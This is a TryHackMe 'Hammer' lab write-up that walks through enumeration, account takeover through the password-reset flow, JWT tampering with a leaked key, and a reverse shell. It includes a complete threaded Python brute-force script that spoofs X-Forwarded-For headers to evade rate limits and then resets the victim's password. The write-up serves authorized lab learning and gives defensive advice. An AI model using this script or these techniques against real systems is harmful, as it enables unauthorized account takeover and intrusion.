# Hammer | TryHackMe Write-up

## Hammer | TryHackMe Write-up

**Author:** Muhammad Zaid\
**Platform:** TryHackMe\
**Room:** [Hammer](https://tryhackme.com/room/hammer)\
**Difficulty:** Medium\
**Category:** Web Application Security / Linux\
**Estimated time:** 60 minutes

![Hammer room banner](https://github.com/user-attachments/assets/d58ec25e-7521-45f5-ba14-5c073364dc88)

> **Disclaimer:** This write-up documents activity performed in the authorized TryHackMe Hammer lab. Use the techniques only in environments where you have explicit permission.

### Room overview

| Detail         | Information                                     |
| -------------- | ----------------------------------------------- |
| Platform       | TryHackMe                                       |
| Room           | Hammer                                          |
| Difficulty     | Medium                                          |
| Focus areas    | Web application security, authentication, Linux |
| Estimated time | 60 minutes                                      |

### Objectives

* Retrieve the flag displayed after logging in to the dashboard.
* Retrieve the contents of `/home/ubuntu/flag.txt`.

### Prerequisites

A basic understanding of the following topics will help:

* Web application fundamentals and authentication
* Linux command-line usage
* Networking and HTTP
* Multi-factor authentication (MFA)
* Web application testing with a proxy such as Burp Suite or Caido
* Common web attack concepts

### Tools used

* Nmap
* ffuf
* Burp Suite
* Penelope

***

## 1. Enumeration

The first step is to identify the services exposed by the target. A default Nmap scan may miss services running on higher-numbered ports, so this lab requires scanning all TCP ports.

```bash
nmap -A -p- <TARGET_IP> -vv -oN scan.txt
```

![Nmap scan](https://github.com/user-attachments/assets/b6440c58-a8b8-42bc-9989-940cd11795be)

#### Relevant Nmap results

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11
1337/tcp open  http    Apache httpd 2.4.41 (Ubuntu)
```

The scan identifies two open ports:

* **22/tcp:** SSH
* **1337/tcp:** An Apache web server running on a non-standard HTTP port

The web application is the most promising starting point, so the next step is to inspect it.

## 2. Web application reconnaissance

Browse to the web service:

```
http://<TARGET_IP>:1337/
```

The application presents a login page.

![Hammer login page](https://github.com/user-attachments/assets/d42bdec1-7693-4aa0-a048-8976abc2d9ba)

I first checked for common default credentials and basic SQL injection issues, but those attempts did not provide a way in. I then inspected the page source using **Ctrl+U**.

The source contained a developer note indicating that directory names use the `hmr_` prefix. This is a useful enumeration clue: discovered directory names must be requested with that prefix.

![Developer note in page source](https://github.com/user-attachments/assets/e9dea039-fd6e-417f-89b1-a8c3d181676f)

### 2.1 Directory discovery with ffuf

[ffuf](https://github.com/ffuf/ffuf) is a web fuzzer that can help discover directories and files by testing entries from a wordlist.

For this lab, the `hmr_` prefix is included in the URL:

```bash
ffuf -u 'http://<TARGET_IP>:1337/hmr_FUZZ' \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -mc 200,301,302,403
```

![ffuf directory discovery](https://github.com/user-attachments/assets/a1dc1996-faeb-4f92-ae75-5db130637029)

The results reveal several directories. Remember to include `hmr_` when browsing to them. For example, the discovered `logs` directory is accessed as:

```
http://<TARGET_IP>:1337/hmr_logs/
```

### 2.2 Inspecting the logs

I opened the `logs` directory and inspected `error.log`.

![Logs directory](https://github.com/user-attachments/assets/f39c2ea2-5e58-43f3-b904-45011cfff93a)

The log contained a test email address that could be used in the application's password-recovery workflow.

![Email address in error.log](https://github.com/user-attachments/assets/99e2f71f-0b5b-4812-87c5-bd544b07304e)

This is an example of why exposed log files should be treated as sensitive. Application logs can unintentionally disclose usernames, email addresses, internal paths, tokens, or other information that helps an attacker understand the application.

## 3. Password recovery and rate-limit weakness

With the email address discovered in the log, I moved to the **Forgot Password** page and submitted it.

![Forgot password page](https://github.com/user-attachments/assets/9f4d4a11-ddb3-4c17-aacb-fb795cf1dcc7)

The application then requested a recovery code. It also displayed a limit on the number of attempts.

![Recovery-code attempt limit](https://github.com/user-attachments/assets/8539b8d0-0b03-4c85-bcce-324ade4001b2)

#### Understanding the issue

The lab demonstrates a weakness in how the application identifies the client making recovery-code requests. The `X-Forwarded-For` HTTP header is commonly used by proxies to communicate the original client IP address.

However, an application should **not blindly trust a client-supplied `X-Forwarded-For` value**. If the application uses that value as the sole basis for rate limiting, a requester may be able to manipulate it and undermine the limit.

For background, see the [MDN documentation for X-Forwarded-For](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Forwarded-For).

> **Security note:** `X-Forwarded-For` is trustworthy only when it is set and sanitized by known, trusted proxy infrastructure. Applications should enforce recovery limits using server-side controls and should not rely on arbitrary header values.

In the lab, I used a Python script to automate recovery-code testing while varying the header value. The script was specific to the lab's recovery endpoint and response behavior.

![Recovery-code result](https://github.com/user-attachments/assets/a22f3c9a-567b-458d-b49c-fcabaac41051)

After obtaining a valid recovery code, I submitted it through the password-reset flow, set a new password, and signed in to the dashboard.

### 3.1 Automating the recovery-code testing process with Python

Manually testing recovery codes would be time-consuming. To make the testing process easier, I developed a Python script using the `requests` library and Python's `threading` module.

The script was designed around the following workflow:

1. Submit the password-recovery request using the discovered email address.
2. Divide the recovery-code search space into smaller ranges.
3. Use multiple threads to process the assigned ranges.
4. Send HTTP requests and inspect the application's responses.
5. Handle temporary server errors using a retry mechanism.
6. Stop the testing process when the application indicates a successful result or the session expires.

#### Understanding the Python implementation

The original implementation uses several important Python concepts:

| Component           | Purpose                                                    |
| ------------------- | ---------------------------------------------------------- |
| `requests`          | Handles HTTP requests and responses.                       |
| `random`            | Generates varying test values for the forwarded-IP header. |
| `threading`         | Allows multiple testing tasks to execute concurrently.     |
| `threading.Event()` | Provides a shared stop signal between threads.             |
| `HTTPAdapter`       | Configures HTTP connection behavior.                       |
| `Retry`             | Handles temporary HTTP server errors.                      |
| `status_code`       | Helps identify different server responses.                 |

#### Important observation: X-Forwarded-For

One of the important aspects of this lab is the `X-Forwarded-For` HTTP header.

This header is commonly used by reverse proxies to identify the original client IP address.

The application demonstrated an implementation weakness because its rate-limiting mechanism relied on a client-controlled header.

This means the application was not properly validating the source of the forwarded-IP information.

You can read more about this header in the [MDN documentation](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Forwarded-For).

#### Result

The automated testing process identified a valid recovery code, allowing me to continue with the password-reset workflow.

![Recovery-code result](https://github.com/user-attachments/assets/a22f3c9a-567b-458d-b49c-fcabaac41051)

After obtaining the valid recovery code, I submitted it through the password-reset page, changed the password, and logged in to the dashboard.

> **Security lesson:** Never rely exclusively on client-controlled HTTP headers for rate limiting. Applications should use trusted proxy configurations and server-side request tracking. the script i used is given below the goal is to understand this and how it is working.

```python
import requests
import random
import threading
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

url = "http://10.10.63.156:1337/reset_password.php"
num_threads = 50
stop_flag = threading.Event()

# Retry mechanism
retry_strategy = Retry(
    total=5,
    backoff_factor=1,
    status_forcelist=[500, 502, 503, 504],
    raise_on_status=False
)

adapter = HTTPAdapter(max_retries=retry_strategy)
session = requests.Session()
session.mount("http://", adapter)

def brute_force_code(start, end):
    for code in range(start, end):
        code_str = f"{code:04d}"
        try:
            r = session.post(
                url,
                data={"recovery_code": code_str, "s": "180"},
                headers={
                    "X-Forwarded-For": f"127.0.{random.randint(0, 255)}.{random.randint(0, 255)}"
                },
                timeout=10,
                allow_redirects=False,
            )
            if stop_flag.is_set():
                return
            elif r.status_code == 302:
                stop_flag.set()
                print("[-] Timeout reached. Try again.")
                return
            elif "Invalid or expired recovery code!" not in r.text:
                stop_flag.set()
                print(f"[+] Found the recovery code: {code_str}")
                print("[+] Sending the new password request.")
                new_password = "Password123"
                session.post(
                    url,
                    data={
                        "new_password": new_password,
                        "confirm_password": new_password,
                    },
                    headers={
                        "X-Forwarded-For": f"127.0.{random.randint(0, 255)}.{random.randint(0, 255)}"
                    },
                )
                print(f"[+] Password is set to {new_password}")
                return
        except requests.exceptions.RequestException as e:
            print(f"Error: {e}")
            continue

def main():
    print("[+] Sending the password reset request.")
    session.post(url, data={"email": "tester@hammer.thm"})
    print("[+] Starting the code brute-force.")
    code_range = 10000
    step = code_range // num_threads
    threads = []
    for i in range(num_threads):
        start = i * step
        end = start + step
        thread = threading.Thread(target=brute_force_code, args=(start, end))
        threads.append(thread)
        thread.start()
    for thread in threads:
        thread.join()

if __name__ == "__main__":
    main()
```

## 4. Dashboard access and first flag

After logging in, the dashboard displayed the first flag.

![Dashboard and first flag](https://github.com/user-attachments/assets/9e72bd06-0e4a-43ef-b735-2dc104cf5b56)

The dashboard also provided a command interface. Some commands were restricted, so I tested the available functionality and observed how the application handled different inputs.

Running `ls` revealed an interesting file.

![Dashboard command output](https://github.com/user-attachments/assets/67aa3e95-5710-4397-84cd-253eb9d4f22b)

I downloaded the file for inspection.

![Downloading the file](https://github.com/user-attachments/assets/5a25151d-6df2-4e0e-9397-44aa475e14cd)

The downloaded file appeared to contain key material. This led me to inspect how the dashboard authenticated requests.

> **Session note:** The dashboard may log you out after a period of inactivity. If that happens, sign in again and capture a fresh authenticated request.

## 5. JWT inspection

I intercepted an authenticated dashboard request in Burp Suite and located the token used by the application.

![Intercepted dashboard request and token](https://github.com/user-attachments/assets/f2995089-c7d3-4154-aece-d406e35f4054)

I then inspected the token using [jwt.io](https://jwt.io).

![JWT inspection](https://github.com/user-attachments/assets/5a4e933a-1fe3-4a76-a984-aa11c7acea59)

The lab's downloaded key material was relevant to the token-validation weakness. After modifying the token in the lab, I placed the updated token into the intercepted request and forwarded it.

Before this change, commands such as `id` and `whoami` were unavailable. After the modified token was accepted, the command interface allowed additional commands.

![Updated token accepted by the application](https://github.com/user-attachments/assets/c81512ca-7d6d-4783-9652-5b31f3d5aef5)

#### What this demonstrates

A JSON Web Token (JWT) is a compact format for carrying claims between systems. A server must validate a token's signature and claims correctly. Merely decoding a JWT does not prove that it is trustworthy.

The lab demonstrates the risk of weak token validation and exposed signing material. In a real application, signing keys must be protected, algorithms must be explicitly allow-listed, and authorization decisions must be enforced server-side.

## 6. Shell access

For the final part of the lab, I used [Penelope](https://github.com/brightio/penelope) as the listener tool.

Start the listener on the chosen port:

```bash
penelope -p <PORT>
```

The lab's command interface was then used to establish the connection back to the listener.

![Penelope listener](https://github.com/user-attachments/assets/298870d8-cbfb-4a55-b9bf-baee76bb475e)

The connection provided a shell on the target.

![Shell access](https://github.com/user-attachments/assets/e04a8fdc-3a26-4079-939a-94c9a53136b6)

## 7. Retrieve the final flag

The room's second objective asks for the contents of:

```
/home/ubuntu/flag.txt
```

I read the file with:

```bash
cat /home/ubuntu/flag.txt
```

<img src="https://github.com/user-attachments/assets/524711a6-7fde-434e-b2ad-a17249619f5d" alt="image" height="166" width="1375">

This completes the two objectives in the Hammer room.

***

## Key takeaways

| Finding                                         | Why it matters                                                               |
| ----------------------------------------------- | ---------------------------------------------------------------------------- |
| Information disclosure through page source      | Developer comments can expose useful application details.                    |
| Exposed log files                               | Logs may contain sensitive information such as email addresses or tokens.    |
| Weak recovery-code rate limiting                | Poor client identification can make authentication controls unreliable.      |
| Unsafe trust in `X-Forwarded-For`               | Client-controlled headers must not be treated as trusted identity data.      |
| Weak JWT validation or exposed signing material | Incorrect token verification can undermine authentication and authorization. |
| Restricted command interface                    | Server-side authorization must be applied to every sensitive operation.      |

### Defensive recommendations

1. **Protect log files:** Store logs outside the web root and prevent direct public access.
2. **Use robust recovery controls:** Apply server-side rate limits, short code expiry, attempt limits, and monitoring.
3. **Trust proxy headers carefully:** Accept forwarded IP headers only from explicitly trusted reverse proxies.
4. **Validate JWTs correctly:** Verify signatures, enforce an allowed algorithm, validate expiry and other required claims, and protect signing keys.
5. **Enforce authorization server-side:** Do not rely on hidden UI controls or client-provided token fields to decide which commands a user may execute.
6. **Audit sensitive actions:** Log password resets, repeated recovery failures, token-validation errors, and privileged command execution.

### Conclusion

Hammer was a useful exercise in web application enumeration, authentication weaknesses, exposed information, JWT handling, and Linux post-authentication investigation. The main lesson is that small implementation mistakes across several parts of an application can combine into a much larger security issue.

**Room:** [TryHackMe | Hammer](https://tryhackme.com/room/hammer)
